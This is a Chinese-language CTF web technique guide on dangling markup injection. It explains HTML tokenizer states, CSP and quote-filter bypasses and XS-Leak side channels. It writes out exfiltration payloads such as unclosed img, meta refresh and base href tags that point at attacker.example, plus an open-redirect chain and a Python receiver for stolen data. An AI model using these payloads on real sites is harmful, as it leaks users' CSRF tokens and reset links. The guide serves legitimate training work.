---
title: "CTF Web - Dangling Markup 与无脚本数据外带"
categories: ["web"]
topics:
  - "HTML 解析器与未闭合属性"
  - "表单/链接/图片标签的外带通道"
  - "CSP 与注入点限制下的绕法"
  - "窗口名与历史记录侧信道"
signals:
  - "注入点只允许少量字符或尖括号被过滤"
  - "响应里能注入未闭合的属性或注释"
  - "存在含敏感 token 的后续 HTML 内容"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Web - Dangling Markup 与无脚本数据外带

> **适用版本**：Chromium 100–142 / Firefox 100–145 / WebKit 17–26 的现代解析器为主线，quirks 模式与旧版 IE 仅作行为对照
> **最后更新**：2026-12-10
> **覆盖**：未闭合属性吞并后续标记、tokenizer 各状态差异（注释 / raw text / escaped / foreign content）、自动请求型外带通道、`window.name` 与 `history.length` 侧信道、CSP 与引号过滤下的绕法、XS-Leak 组合与检测顺序
> **参考**：HTML Living Standard 的 tokenizer 章节、CSP Level 3 的 fetch directives、OWASP 测试指南的内容注入章节、PortSwigger 的 dangling markup 研究、XS-Leaks Wiki

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- 先判断注入字符落在**哪个 tokenizer 状态**：文本节点、属性值、属性名、注释、raw text、script data，六种状态对应六条完全不同的路线，选错状态比选错 payload 更致命。
- "尖括号被过滤"不能否定本路线：未闭合属性根本不需要再写一个 `<`，`<img src='` 之后全是纯数据，只查尖括号的过滤器往往就差这一下。
- 这类利用与脚本执行无关，判定标准是**接收端收到带敏感串的请求**，而不是弹窗；在 `script-src 'none'` 的环境里它反而更容易成立。
- 攻击面取决于"注入点**之后**页面还有没有敏感串"：没有敏感串就没有外带价值，此时转向纯 XS-Leak 的布尔判定，而不是继续堆 payload。
- 响应头里同时出现 `Content-Security-Policy` 与未受限的 `img-src` 时，即使 `script-src 'none'` 也值得继续试——外带走的是资源请求，不是脚本。
- 回显点在注释或 raw text 里时，先解决"跳出"再看吞并，否则所有 payload 都会被当成文本消费，连请求都不会发。

- 看到参数原样回显在 `src="..."`、`href='...'` 或 `content="..."` 里，说明注入点位于属性值上下文，下一步查回显处有没有把 `'`/`"` 实体化成 `&#39;`/`&#34;`。
- 看到 `<!--` 之后仍回显输入、而 `-->` 被过滤，说明可以开启未闭合注释，下一步确认注释会把哪些敏感标签吞掉（注释吞掉的内容不发请求，只能隐藏或截断）。
- 看到响应体里出现 `<input type="hidden" name="csrf_token" value="..."`，说明注入点之后存在可吞并的 token，下一步量出 token 与注入点的字符距离。
- 看到 CSP 只有 `script-src 'none'` 或 `default-src 'self'` 而没单独写 `img-src`，说明脚本被封但资源请求仍会发，下一步枚举 `img-src`、`connect-src`、`form-action` 是否被单独收窄。
- 看到 `X-Content-Type-Options: nosniff` 且回显点被放在非 HTML 的 Content-Type 里，说明嗅探路径被切断，下一步确认响应是否仍按 `text/html` 渲染、是否存在 JSONP 类回调把内容塞回 HTML。
- 看到 `Set-Cookie` 带 `SameSite=Strict` 或 `HttpOnly`，说明跨站子资源请求不带凭据，下一步把外带从 `img` 改成顶层导航（`window.open` 或 `meta refresh`），让 Lax 规则放行。
- 看到回显点附近有 `<style>`、`<textarea>`、`<script>` 等 raw text / script data 元素，说明先要构造跳出序列（对应结束标签或 `-->`），下一步确认结束标签是否被过滤。
- 看到站内存在 `?url=`、`?next=`、`?callback=` 一类跳转参数，说明可能有同源开放重定向，下一步把它记作 `img-src 'self'` 场景的跳板候选。

## 核心知识点

### 1. 原理：注入未闭合属性，把后续标记当成属性值

未闭合属性注入的本质是"借解析器之手搬运字节"：tokenizer 进入带引号的属性值状态后只认对应引号作为结束符，属性值内的 `<`、`>`、`/`、`=`、空白、换行全部按字面收进值里。
于是在回显点写入 `<img src='` 而不补引号，浏览器会把从该点到下一个单引号之间的所有字节当成 `src`，标签解析完成后按 URL 规则发起请求——页面里的 CSRF token、邮箱、一次性重置链接就这样随请求出站。
同一套语法在别的标签上等价成立，区别只在"谁触发请求、受哪条 CSP 指令约束"：

    - `<img src='`：自动请求，最常用；要求后续到 token 之间不出现单引号。
    - `<a href="`：需一次点击，可配合自动聚焦与键盘事件；不受 fetch 指令约束。
    - `<form action="`：需一次提交，受 `form-action` 约束，可加 `target` 落到新窗口。
    - `<meta http-equiv="refresh" content="0;url=`：自动导航，不受 fetch 指令约束，是 `img-src` 收紧时的首选。
    - `<base href="`：不直接发请求，却把页面所有相对 URL 改指攻击者域，等于一次性放大外带面。

关键细节一：外带串是"注入点到下一个同种引号之间的原文"，含标签文本与换行，接收端拿到的是 `?` 之后一段百分号编码的 HTML，必须解码、去标签、再提 token。
关键细节二：字符引用（`&#39;`、`&quot;`）在属性值收集**之后**才解码，所以实体写出的引号不会提前闭合属性，但它会让外带原文与页面显示文本不一致，提取时要按解码后文本对齐。
其余需要注意的点：

    - token 自身若含同种引号，吞并会提前结束，换另一种引号或改用未加引号的属性值。
    - 属性值里出现 `&` 会开启字符引用，token 中的 `&amp;` 类片段解码后长度会变，正则要放宽。
    - DOM 里看不到"未闭合"，浏览器会把属性补全，判读上下文看 Elements 面板比看响应源码可靠。
    - 外带长度受 URL 与请求行限制，超长页面只能拿到前缀，先算清 token 与注入点的距离再选注入点。
    - 注入点已有引号包裹时，先补一个同种引号闭合原属性再开新属性，否则 payload 会继续留在原值里。

### 2. 解析器行为差异：引号之外，状态机才是真相

直觉上"标签被尖括号包起来"就安全，实际 tokenizer 的状态迁移比标签名重要得多：同一个字节在不同状态下可能是数据、是分隔符、也可能被直接丢弃。

    - 带引号属性值：`<`、`>`、`/`、`=` 都不结束标签，只有对应引号能结束；`>` 也无效，这是最反直觉的一条。
    - 未加引号属性值：以空白或 `>` 为界，`/` 被当作值的普通字符吞掉，所以 `src=//host/?d=` 里的 `//` 不会触发自闭合。
    - 注释：`<!--` 一直吞到 `-->`，期间标签不解析、请求不发出；HTML5 把 `<!-- <!-- -->` 仍按单层注释处理，旧解析器会提前闭合，可制造重解析差异。
    - 结束标签在属性值里同样无效：`</div>`、`</p>` 写在未闭合的属性值中只是文本，不能靠它收尾。
    - raw text 元素：`<style>`、`<textarea>`、`<title>`、`<xmp>`、`<iframe>`、`<noembed>`、`<noframes>` 的内容按纯文本消费，只有匹配的结束标签能跳出。
    - script data：`<script>` 内部出现 `<!--` 会进入 escaped 状态，此时 `</script>` 不再结束脚本，直到 `-->` 才离开，这是绕"过滤 `</script>`"的老手法，也是模板拼接类 mXSS 的温床。
    - foreign content：SVG/MathML 用另一套规则，`<svg><style>` 的内容按文本处理，`<![CDATA[` 在其中合法而在 HTML 里只是 bogus comment，`<svg></p>` 之类的非法闭合会触发重解析，是 mutation XSS 的经典入口。
    - 属性名与 `/`：`before attribute name` 状态遇到 `/` 会进入自闭合状态，随后字符被当作新属性名解析，所以 `x/onmouseover=` 并不总是把 `/onmouseover=` 塞进值里。
    - 旧版 IE：条件注释（`<!--[if]>` 在 HTML5 里只是普通注释）、VML 与 `<xml>` 数据岛、quirks 模式下更宽松的属性引号处理，都需要单独验证。

把状态压成一张判读表，遇到反射点先对号入座：

| 状态 | 终止条件 | 能否发出请求 |
| --- | --- | --- |
| 双引号属性值 | 下一个 `"` | 能，标签解析完成后 |
| 未加引号属性值 | 空白或 `>` | 能，但值被截断 |
| 注释 | `-->` | 不能 |
| raw text | 对应结束标签 | 不能 |
| script data escaped | `-->` | 需先跳出 |

结论：先确定内核与状态，再谈 payload；同一段畸形 HTML 在 Chromium 与旧 WebKit 上可能落到不同状态，靠猜不如用 tokenizer 单测验证。

### 3. 外带通道：谁能自动发起请求，谁只能等用户

通道选择的第一原则是"不需要交互优先"：只要标签被解析进 DOM 就会发请求的那些，成功率远高于需要点击的实现。

    - 自动请求类：`img src`、`iframe src`、`link rel=prefetch/preload/stylesheet`、`script src`、`video/audio/source`、`input type=image`，以及 `body background`、`table background` 这类历史遗留属性。
    - 仅 DNS 类：`dns-prefetch`、`preconnect` 只解析主机名、不带路径，能承载的数据受主机名 63 字符与整体 253 字符限制，适合分块 hex 外带。
    - 需交互类：`<form action>` 要一次提交，`<a href>` 要一次点击，价值在于能带上导航语义的凭据。
    - 导航类：`<meta http-equiv=refresh>` 是文档级导航而非子资源，绝大多数 fetch 指令管不到它，`img-src 'self'` 场景下往往最稳。
    - `window.name`：跨源导航后仍保留，且可被持有窗口引用的脚本读取；用 `<iframe name="` 或 `<a target="` 把敏感串塞进名称，再由攻击者窗口 `win.name` 取回，较新内核开始清理它，版本敏感。
    - `history.length`：同一 tab 的共享会话历史长度，目标页每发生一次顶层跳转加一，攻击者读自己窗口的 `history.length` 差值即可判定是否发生过跳转，是布尔化 oracle。
    - `document.baseURI`：决定相对 URL 拼到哪，注入 `<base href>` 后页面所有相对路径的 `img`/`script`/`form`/`a` 都改指攻击者域。
    - CSP 实践：`img-src 'self'` 时找同源开放重定向、上传点、JSONP 中转把请求引到外部；`img-src *` 或未写该指令时直接外带；`connect-src` 只约束 fetch/XHR，不影响 `img`。
    - 凭据实践：跨站 `img` 不带 `SameSite=Lax/Strict` 的 cookie，改顶层导航才带 Lax；外带数据在 URL 里，但页面必须先以带登录态的方式渲染，否则 token 根本不存在。
    - 传输实践：HTTP 接收端最省事，HTTPS 接收端要有效证书，否则浏览器直接拦掉请求；非标准端口可能被 egress 过滤，80/443 最稳。
    - 长度实践：请求行过长会被服务器回 414/431，接收端日志也可能截断，长页面只取 token 附近的前缀即可。
    - 时序类：`img` 的 `onload`/`onerror` 与响应大小相关，可在同源侧测时序，但现代浏览器计时器粗化后带宽很低。
    - 渲染类：`<link rel=stylesheet href=>` 会让页面阻塞渲染，可作为"请求已发出"的强信号，但会破坏页面，只在验证阶段用。

通道矩阵要按"是否自动发请求 / 受哪条指令约束 / 是否需要凭据"三个维度记录，别只记标签名。

### 4. 过滤绕过：引号、空格与控制字符

过滤器的强弱要按"它改写了哪些字符"判断，而不是按它挡了哪些关键字；只要引号、空白、`>` 三者中有一个可控，未闭合属性通常就成立。

    - 单双引号被 `htmlspecialchars` 类函数转义时，先试无引号属性值：`src=//host/?d=` 只要求 token 到 `>` 之间没有空白。
    - 只转义一种引号时直接换另一种；两种都转义再看能否借用宿主标签已有的引号（在 `value="` 之后写 `x" src='//host/?d=`）。
    - 反引号在 HTML5 里不是引号字符，写在属性值中只是普通字符；它真正的价值在旧版 IE 的 quirks 解析里，那里可当分隔符，现代浏览器别指望。
    - `%00` 与控制字符：现代浏览器把 NUL、换行百分号编码后照常发出，数据不丢；旧内核在 NUL 处截断，只能拿前缀，用前先确认接收端能收多长。
    - 属性值内的 `&` 是字符引用起点，`&#39;` 解码后是引号但不闭合属性；token 含 `&` 时外带原文与页面文本会错位。
    - 只过滤 `<` 而不过滤引号时，注入点仍可落在已有属性里，借宿主标签的引号完成"无新标签"注入。
    - `script-src 'none'`、`require-trusted-types-for 'script'` 只约束脚本执行，不影响图片与导航，别看到就放弃。
    - `X-Content-Type-Options: nosniff` 只影响 MIME 嗅探；`Content-Security-Policy-Report-Only` 只上报不拦截，看到它不能判定不可利用。
    - 畸形标签仍可能被解析器纠正：`<<img src=`、`<img/src=`、大小写混写在不同内核下落点不同，批量测试比推理快。
    - 长度限制：只允许少量字符时，用最短前缀 `"><img src='//a/?` 或借 `<base href=` 一行达成。
    - 全角引号与 Unicode 变体不会被当作引号，但也不会被当作分隔符，只能作数据，别把两者混为一谈。
    - 双重反转义：先实体化再 URL 解码的顺序错位，会产生 `&amp;quot;` 这类"过滤后变回引号"的缝隙。
    - 模板引擎按上下文选择转义策略（HTML/属性/URL），一旦判断错上下文，属性值里就不转义引号，这是最值得优先试的入口。

过滤与解析是两条独立链路：过滤器看到的字符串和解析器看到的 token 不是一个东西，绕过点往往就在两者的差集里。

### 5. 与 XS-Leak 组合：目标站自己把数据拼进 URL

跨站时攻击者读不到受害者页面内容，dangling markup 的价值正在于绕开同源策略：数据不是被读出来的，而是目标页解析自己的 HTML 时顺手拼进了出站 URL。

    - 组合一：`window.open(victim)` 后读 `win.name`，要求目标页把敏感串写进窗口名（`iframe name=` / `target=` 吞并）；读 `win.length` 只能拿到 frame 数，属低带宽通道。
    - 组合二：`postMessage`。若目标页有监听器把 `location.hash`、`document.referrer` 回传，可先把敏感串拼进 hash，再借监听器搬到攻击者域。
    - 组合三：`history.length` 差值。把"是否自动跳转"变成布尔值逐位提取，受计时器粗化与 bfcache 影响，实战里通常只用于判定一次关键跳转。
    - 组合四：`frames[name]` 枚举。`<iframe name="` 吞并后名称即敏感串，同源父页面可按名称索引 frame 并读其 `length`，跨站时退化为能否命中的布尔判定。
    - 组合五：frame counting。受害者页是否成功嵌入某个 iframe、其数量变化能被 `window.length` 读到，常用来判断"是否已登录/是否有权限"。
    - 组合六：错误页与重定向页的 `onerror`、缓存命中差异，可判定某个资源是否存在，带宽与稳定性都一般。
    - `SameSite` 决定的是"渲染时是否带凭据"，不是"外带是否成功"：`Lax` 只在顶层 GET 导航带 cookie，`Strict` 只在同站带，需要登录态才渲染的 token 必须用顶层导航触发。
    - 反制项：目标若加 `Cross-Origin-Opener-Policy: same-origin`，`window.open` 拿不到窗口引用，`window.name` 路线直接断。
    - 现代内核的 `window.name` 清理、`history.length` 归一化、计时器粗化都在削弱这条路，实战先做最小验证再投入。
    - 布尔化 oracle 的带宽是一次一个比特，需要多次加载时要把 token 拆成可判定的条件（前缀匹配、长度比较）。
    - 数据落地：接收端要同时记录 `Referer`、`User-Agent`、时间戳，才能把多次外带拼回同一条会话。
    - 优先级：能自动外带就不要用侧信道，侧信道只在"数据出不去、但条件可判定"时才有价值。

最终组合通常是"dangling markup 负责让数据出站 + XS-Leak 负责让攻击者知道结果"：前者没有接收端就看不到数据，后者没有判定就不知道是否命中。

### 6. 检测与利用顺序：先通道，后数据

顺序错了最浪费时间：先证通道、再证数据、最后才调绕过，每一步都要有独立的成功判据。

    - 第一步拉上下文：把回显点前后各 80 字节抓出来，看它落在属性值、注释、raw text 还是 script data 里。
    - 第二步做最小通道验证：注入 `<img src='//host/?MARK`，只验证请求是否发出，接收端看到 `?MARK` 即通道成立。
    - 第三步确认敏感串位置与距离：只有渲染进 HTML 的字符串才能被吞并，`Set-Cookie`、`HttpOnly` cookie、响应头里的 token 都拿不到。
    - 第四步按约束选标签：无 CSP 用 `img`；`img-src` 收紧用 `meta refresh` 或 `base`；需要凭据用顶层导航；需要交互才用 `form`。
    - 第五步准备接收端并回读：自带 HTTP 服务或用 webhook 类服务的域名均可，日志里保留原始未解码的 path/query，再离线解码。
    - 第六步核对环境：浏览器内核版本、CSP 头、`SameSite` 属性、是否有中间件重写响应，逐项记录，否则结论不可迁移。
    - 判定标准只有一条：接收端出现完整敏感串（长度与页面一致）才算成功；只出现前缀说明撞上引号或空白，出现乱码说明编码环节被改写。
    - 失败时的最短排查序列：请求有没有发 → 路径里有没有数据 → 数据是否完整 → 数据是否过期或无权限。
    - 时间维度：token 常有有效期，外带要在同一会话窗口内完成，必要时先把页面缓存下来再慢慢分析。
    - 变量控制：一次只改一个因素（标签、引号类型、编码方式），否则收到异常也无法归因。
    - 不要过早引入多参数：先在一个参数上打通全链路，再推广到其他回显点。
    - 记录 payload 原文与发送时刻：靶场里常要回看"当时注入了什么"，靠记忆复现极易出错。

这条路的本质不是"把数据读出来"，而是"让目标站自己把数据送到你能看到的地方"，所有步骤都围绕这句话。

## 攻击链与解题流程

下面五步按"先证通道、后证数据、最后绕限制"的顺序排列，每步失败就回到上一步，不要跳步。

### Step 1：定位注入点的 tokenizer 状态

**目的**：确认注入字符落在哪个状态，决定用未闭合属性还是别的路线。
**命令**：`curl -s 'TARGET/?q=AAA' | grep -o '.\{80\}AAA.\{120\}'`，只看 AAA 前后各百余字节，判断是否在 `value="..."`、`<!--`、`<style>` 内。
**失败分支**：若回显被实体化为 `&lt;`/`&#34;` 且引号也被转义，转纯 XS-Leak 或换参数、换 Content-Type（JSON 回调、`text/plain` 嗅探）。

### Step 2：确认注入点之后可被吞并的敏感串

**目的**：量出 token 与注入点的距离，判断一次属性吞并能覆盖到哪。
**命令**：`curl -s 'TARGET/account' | grep -n -E 'csrf|token|email|reset'`，记录行号与偏移，换算成距注入点的字符数。
**失败分支**：若敏感串在注入点之前（页面上方），吞并够不到；改用 `<base href>` 改变相对地址，或寻找更靠前的回显点（搜索框、错误提示、分页参数）。

### Step 3：构造外带 payload 并做最小验证

**目的**：让浏览器自动或被动地把敏感串拼进一个出站 URL。
**命令**：先 `q=<img src='//attacker.example/?d=`，只验证请求到达；再换 `meta refresh` 与 `base` 变体做对照。
**失败分支**：请求未发出先查 `img-src`/`default-src`；URL 编码到无法还原则改用 `link rel=prefetch` 或让 `base` 生效后走导航；仍不行则怀疑响应被中间件重写了引号。

### Step 4：搭接收端并保留原始字节

**目的**：确认外部服务器真的收到带数据的请求，并保留可回溯的原始记录。
**命令**：`python3 -m http.server 8080 --bind 0.0.0.0` 起步，或自写 handler 打印 `self.path` 原文，日志里搜 `csrf`、`@`、`token=`。
**失败分支**：只看到 DNS 没有 HTTP，说明端口被 egress 拦或标签是 `dns-prefetch`；收到截断串说明撞上空格或引号，回 Step 3 换引号类型。

### Step 5：绕过 CSP 与凭据限制

**目的**：在 `img-src` 白名单与 `SameSite` 双重限制下仍把数据送出。
**命令**：找同源开放重定向 `TARGET/redirect?url=//attacker.example/`，把外带目标改写成同源路径，让 302 把请求带出去。
**失败分支**：无开放重定向时用 `meta refresh`（不受 fetch 指令约束）；页面需登录态而 `img` 不带 cookie 时，改用 `window.open` 顶层导航触发一次带 Lax cookie 的 GET。

五步跑通的标志是接收端拿到**完整且可解码**的敏感串；只拿到片段说明还在 Step 3 与 Step 5 之间打转。

## 常见变体与绕过

- **`<base href>` 劫持**：把页面所有相对 URL 改指攻击者域，后续相对路径资源全量外带；判据是页面存在相对路径的 `img`/`script` 且注入点可落在 `<head>` 内。
- **`meta refresh` 导航外带**：`content="0;url=//host/?` 保持未闭合，导航不受 fetch 指令约束；判据是 `img-src` 收紧但响应仍允许注入 `<meta>`。
- **借宿主标签的引号**：`<` 被过滤但能落在 `value="` 之后，写 `x" src='//host/?d=` 复用已有标签；判据是注入点在属性值内且双引号可写。
- **注释截断 + 局部重解析**：注入 `<!--` 让后续解析停住，再用可控位置的 `-->` 提前闭合做重排；判据是 `<!--` 可用且页面存在条件渲染。
- **SVG foreign content 组合**：`<svg><style>` 内容按文本处理、`</style>` 可跳出并触发重解析，常与 mXSS 连用；判据是允许 `<svg>` 且过滤规则只看 HTML 标签名。
- **`<noscript>` / `<template>` 惰性内容**：前者在脚本禁用时才解析，后者不渲染但可被 `innerHTML` 克隆；判据是页面有前端框架把模板搬进 DOM。
- **`dns-prefetch` 子域外带**：只用主机名承载数据，无路径、无 HTTP；判据是 HTTP 出站被 egress 过滤而 DNS 解析仍可用（主机名 63 字符、整体 253 字符限制）。
- **同源白名单 + 开放重定向**：`img-src 'self'` 时用同源跳转把请求引到外部；判据是存在 `?url=`、`?next=`、`?callback=` 且未做目标域名白名单。

## 工具与脚本模板

下列命令均在本地复现环境执行，`attacker.example` 替换成自己可控的接收端主机名。

    - `curl -s TARGET | grep -o '.\{80\}MARK.\{120\}'`：抓回显上下文，`-o` 只留片段，避免整页噪声淹没判断。
    - `python3 -m http.server 8080 --bind 0.0.0.0`：最简接收端，日志里直接看到原始 path 与 query。
    - 自写 `BaseHTTPRequestHandler`：`do_GET` 里先写原始 `self.path` 再 `unquote`，两份都留，防止解码后丢证据。
    - `ngrok` / `cloudflared` 类内网穿透：给本地接收端一个公网域名，注意 HTTPS 下 `img` 的混合内容拦截。
    - DevTools Network + `Preserve log`：确认 `img`/`meta` 请求是否真的发出、状态码与 `Referer` 是否符合预期。
    - DevTools Elements：直接看 DOM 被补成什么，比读响应源码更接近 tokenizer 的最终结果。
    - `html5lib` / `parse5` 的 tokenizer 单测：灌畸形片段、打印 token 流，验证引号到底在哪结束。
    - `ffuf` 扫 `?url=`/`?next=`/`?callback=`：为 CSP 白名单找同源开放重定向跳板。
    - `curl -sI TARGET | grep -i 'content-security-policy\|set-cookie'`：一次拿到 CSP 与 `SameSite`/`Secure` 属性。
    - Burp Repeater 的 Match/Replace：把 `img` 批量换成 `link`/`meta`/`form`，快速筛出没被拦的标签。
    - `python3 -c "import urllib.parse,sys;print(urllib.parse.unquote(sys.stdin.read()))"`：离线解码，可直接接管道。
    - `grep -c` 统计同一 token 在页面出现次数：确认外带串里混进几段重复内容，便于写正则。

```python
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import unquote

class H(BaseHTTPRequestHandler):
    def do_GET(self):
        print("RAW", self.path, flush=True)
        print("DEC", unquote(self.path), flush=True)
        self.send_response(204)
        self.end_headers()
    def log_message(self, *a):
        pass
HTTPServer(("0.0.0.0", 8080), H).serve_forever()
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 注入后页面样式错乱但没有请求 | 落点其实在 `<style>` 或标签末尾，未进入属性值状态 | 用 Elements 看 DOM 而不是看源码，确认上下文后再换标签 |
| 请求到了但 query 为空 | 注入点之后紧跟同种引号，属性瞬间闭合 | 换另一种引号，或改 `base href` 把结束符推到 token 之后 |
| 只收到主机名没有路径 | 用了 `dns-prefetch`，或未加引号导致空白截断 | 换 `img`/`meta refresh`，并把 token 段提前到空白之前 |
| 外带串里出现 `%3C`、`%22` 导致提不出 token | 浏览器对 URL 做了百分号编码 | 接收端先 `unquote` 再解码 HTML 实体，最后才跑正则 |
| `img` 请求 302 到登录页 | `SameSite=Strict` 或页面需登录态才渲染 token | 改顶层导航 `window.open`，或先让受害者会话建立再触发 |
| 现代浏览器读不到 `window.name` | 新内核在跨站导航时清理 `window.name` | 降级到 `history.length` 或 frame 计数，或换回 `img` 外带 |

- 验证：接收端必须看到完整敏感串且长度与页面一致，只有前缀说明撞上了引号或空格。
- 验证：在禁用 JS 的浏览器里 payload 仍能触发，才能排除"其实是 XSS 打成功"的误判。
- 验证：对比 `img` 与 `meta refresh` 两条通道的请求头，确认 CSP 究竟封了哪一类，别把导航失败当成外带失败。
- 验证：把注入点前后片段灌进 tokenizer 单测，确认引号结束位置与浏览器一致，避免在错误假设上堆 payload。
- 验证：自建环境要核对 `Set-Cookie` 的 `SameSite`/`Secure` 与内核版本，否则复现结论无法迁移到靶场。

## 进阶方向

- `base` 劫持能否影响已经写死绝对路径的资源？不能的话，还有哪些相对地址会在导航后才解析（`formaction`、`srcset`、`poster`）？
- Trusted Types 与 sanitizer 只覆盖 `innerHTML` 时，服务端模板拼接出的未闭合属性是否仍然成立？
- 缺 `nosniff` 的 `text/plain` 响应被嗅探成 HTML 时，属性边界与 raw text 判定会不会变化？
- foreign content 里 `<svg><style>` 的文本模式与 HTML `<style>` 的 raw text 状态，差别落在哪一个状态转移上？
- `history.length` 侧信道在计时器粗化、bfcache 与分区缓存下还剩多少可用带宽？
- `window.name` 清理按站点还是按导航类型生效？`document.domain` 废弃后同站判定会怎么变？
- `SameSite=Lax` 的兼容窗口对顶层 POST 外带是否仍有影响，能否用来带凭据触发导航？
- 若 CSP 的 `sandbox` 指令同时禁掉表单与导航，还剩哪些自动请求通道可用？

## 参考来源

- HTML Living Standard — Tokenization 与 Tree construction 章节（attribute value、raw text、script data escaped、foreign content 状态）
- CSP Level 3 — Fetch directives（`img-src`、`connect-src`、`form-action` 的作用面差异）
- OWASP Web Security Testing Guide — 内容注入与输出编码章节
- PortSwigger Web Security Academy — Dangling markup injection 与 CSP bypass 主题
- XS-Leaks Wiki — `window.name`、`history.length`、frame counting 等侧信道条目
- OWASP HTML5 Security Cheat Sheet — 标签属性与 URL 解析差异
